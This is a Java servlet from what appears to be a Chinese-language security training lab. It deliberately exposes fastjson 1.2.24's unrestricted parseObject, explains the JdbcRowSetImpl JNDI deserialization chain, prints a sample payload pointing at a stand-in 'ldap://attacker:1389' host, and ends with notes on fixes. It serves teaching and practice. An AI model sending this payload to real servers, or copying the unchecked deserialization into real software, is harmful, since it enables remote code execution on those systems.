/*
 * SecLab · Tomcat 注入靶场 — L4 Fastjson 反序列化
 *
 * 漏洞成因：fastjson 1.2.24 的 JSON.parseObject 支持 @type 指定任意类，
 * 反序列化时会自动调用该类的 setter。com.sun.rowset.JdbcRowSetImpl
 * 的 setDataSourceName + setAutoCommit 组合会触发 JNDI lookup，
 * 数据源指向攻击者 LDAP 即可加载远程类。
 *
 * 这是 2019 年最典型的 fastjson 1.2.24 RCE 链。修复版本 1.2.25 加了
 * 黑名单，1.2.83 引入 safeMode 彻底禁用 @type —— 末尾有对照说明。
 */

import java.io.IOException;
import java.io.PrintWriter;
import com.alibaba.fastjson.JSON;
import javax.servlet.ServletException;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;

public class FastjsonServlet extends HttpServlet {

    @Override
    protected void doPost(HttpServletRequest req, HttpServletResponse resp)
            throws ServletException, IOException {
        doGet(req, resp);
    }

    @Override
    protected void doGet(HttpServletRequest req, HttpServletResponse resp)
            throws ServletException, IOException {
        resp.setContentType("text/plain; charset=UTF-8");
        PrintWriter out = resp.getWriter();

        String json = req.getParameter("json");
        if (json == null) {
            out.println("L4 · Fastjson 1.2.24 反序列化");
            out.println("POST /fastjson  json=<payload>");
            out.println("");
            out.println("示例（触发 JNDI 外带到 attacker）：");
            out.println("{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\","
                    + "\"dataSourceName\":\"ldap://attacker:1389/L4\",\"autoCommit\":true}");
            return;
        }

        out.println("parsing: " + json);
        try {
            // 唯一的问题就在这里：无限制的 parseObject
            Object obj = JSON.parseObject(json);
            out.println("OK class=" + (obj == null ? "null" : obj.getClass().getName()));
        } catch (Throwable t) {
            // fastjson 会包装异常，但 lookup 早已发生 —— 外带不依赖响应
            out.println("EX: " + t.getClass().getName() + ": " + t.getMessage());
        }
    }

    /*
     * 修复对照：
     *   1. 升级到 fastjson >= 1.2.83 并开启 safeMode：
     *      ParserConfig.getGlobalInstance().setSafeMode(true);
     *      —— @type 被完全忽略，任何 gadgets 都失效。
     *   2. 或换用 Jackson / Gson 并关闭 default typing。
     *   3. 绝不要对用户可控 JSON 开 autoTypeSupport。
     */
}
